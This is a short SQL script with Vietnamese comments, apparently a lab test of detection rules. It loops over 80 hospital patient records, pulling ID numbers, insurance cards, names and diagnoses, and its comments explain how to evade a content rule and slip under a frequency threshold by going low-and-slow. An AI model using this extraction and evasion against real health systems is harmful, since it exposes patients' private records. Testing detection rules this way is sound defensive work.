-- variant_scripted_rowbyrow_exfil_P4C.sql - Kich ban 3, pha P4C (LAN TRANH): TRICH XUAT LAP tung ho so.
-- Muc dich: ne luat NOI DUNG/DANH TINH cua SC3-V4 bang cach nguy trang GIONG HE HIS tra cuu le:
--   moi cau SELECT ... WHERE MaBenhAn = 'BA2026_000x' (khop mau "MaBenhAn = 'BA..." -> V4 BO QUA).
-- Dung dynamic EXEC literal: moi vong = 1 CAU LENH RIENG (literal) -> SQL Audit ghi 1 Event 33205/vong (dam bao ~80 event),
--   va statement log ra la literal 'BA2026_000x' (khong phai bien @id) de khop mau tra cuu le.
-- Lap ~80 cau trong vai giay -> cum 33205 SELECT/phut vuot nguong -> SC3-V3 (nguong tan suat) BAT.
-- Lab co lap. MITRE T1005. Chay khi audit con ON (truoc disable_sql_audit).
-- GIOI HAN: lap CHAM (low-and-slow ~10 ho so/phut) nam duoi cua so 1 phut cua V3 -> xem muc Giới hạn quyen.
SET NOCOUNT ON;
SELECT SYSUTCDATETIME() AS P4C_BatDau;
GO
DECLARE @i INT = 1, @sql NVARCHAR(600);
WHILE @i <= 80
BEGIN
    DECLARE @id VARCHAR(20) = 'BA2026_' + RIGHT('0000' + CAST(@i AS VARCHAR(4)), 4);
    SET @sql = N'SELECT MaBenhAn, SoCCCD, MaTheBHYT, HoTen, ChanDoanICD10, PhacDoDieuTri, DaKySoTT13 '
             + N'FROM HIS_ClinicDB.dbo.HoSoBenhAn WHERE MaBenhAn = ''' + @id + N''';';
    EXEC (@sql);
    SET @i = @i + 1;
END
GO
SELECT SYSUTCDATETIME() AS P4C_KetThuc;
GO
